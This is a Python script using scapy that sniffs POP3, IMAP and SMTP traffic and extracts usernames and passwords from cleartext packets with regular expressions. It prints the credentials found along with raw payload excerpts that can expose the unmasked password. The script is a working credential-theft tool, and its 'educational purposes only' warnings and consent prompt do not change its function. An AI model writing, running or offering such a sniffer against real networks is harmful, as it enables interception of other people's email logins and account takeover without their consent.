#!/usr/bin/env python3
"""
Email Credential Sniffer
Captures email credentials from network traffic
FOR EDUCATIONAL PURPOSES ONLY - Use only on networks you own or have permission to monitor
"""

from scapy.all import *
import argparse
import re
import sys

def packet_callback(packet):
    """Process packets to find email credentials"""
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        try:
            payload = packet[Raw].load.decode('utf-8', errors='ignore')
            
            # Check for email protocols (POP3, IMAP, SMTP)
            if packet[TCP].dport in [110, 995, 143, 993, 25, 587]:
                # Look for username patterns
                username_patterns = [
                    r'USER\s+(\S+)',
                    r'LOGIN\s+(\S+)',
                    r'AUTH\s+LOGIN\s+(\S+)',
                    r'user[=:]\s*(\S+)',
                    r'username[=:]\s*(\S+)',
                ]
                
                # Look for password patterns
                password_patterns = [
                    r'PASS\s+(\S+)',
                    r'PASSWORD\s+(\S+)',
                    r'pass[=:]\s*(\S+)',
                    r'password[=:]\s*(\S+)',
                ]
                
                username = None
                password = None
                
                # Extract username
                for pattern in username_patterns:
                    match = re.search(pattern, payload, re.IGNORECASE)
                    if match:
                        username = match.group(1)
                        break
                
                # Extract password
                for pattern in password_patterns:
                    match = re.search(pattern, payload, re.IGNORECASE)
                    if match:
                        password = match.group(1)
                        break
                
                # Print findings
                if username or password:
                    print(f"\n[!] Potential credentials found!")
                    print(f"[*] Server: {packet[IP].dst}:{packet[TCP].dport}")
                    if username:
                        print(f"[*] Username: {username}")
                    if password:
                        # Mask password for security
                        masked_password = password[:2] + '*' * (len(password) - 2) if len(password) > 2 else "***"
                        print(f"[*] Password: {masked_password}")
                    print(f"[*] Full payload: {payload[:200]}")
                    print("-" * 50)
        except:
            pass

def main():
    parser = argparse.ArgumentParser(
        description='Email Credential Sniffer (Educational Only)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
WARNING: This tool is for educational purposes only.
Only use on networks you own or have explicit written permission to monitor.
Unauthorized network monitoring is illegal and unethical.
        """
    )
    parser.add_argument('-i', '--interface', help='Network interface to sniff on',
                       default=None)
    parser.add_argument('-f', '--filter', 
                       default='tcp port 110 or tcp port 995 or tcp port 143 or tcp port 993 or tcp port 25 or tcp port 587',
                       help='BPF filter (default: email ports)')
    
    args = parser.parse_args()
    
    # Strong warning
    print("=" * 60)
    print("WARNING: EMAIL CREDENTIAL SNIFFER")
    print("=" * 60)
    print("This tool is for EDUCATIONAL PURPOSES ONLY.")
    print("Only use on networks you OWN or have EXPLICIT PERMISSION to monitor.")
    print("Unauthorized network monitoring is ILLEGAL and UNETHICAL.")
    print("=" * 60)
    print()
    
    response = input("Do you understand and agree to use this tool responsibly? (yes/no): ")
    if response.lower() != 'yes':
        print("[*] Exiting. Thank you for being responsible.")
        sys.exit(0)
    
    print(f"\n[*] Starting email credential sniffer...")
    print(f"[*] Filter: {args.filter}")
    print(f"[*] Monitoring email protocol ports (POP3, IMAP, SMTP)\n")
    
    try:
        sniff(iface=args.interface, 
              filter=args.filter, 
              prn=packet_callback,
              store=0)
    except KeyboardInterrupt:
        print("\n\n[!] Sniffing interrupted by user")
        sys.exit(0)
    except PermissionError:
        print("[!] Error: Permission denied. Try running with sudo.")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()

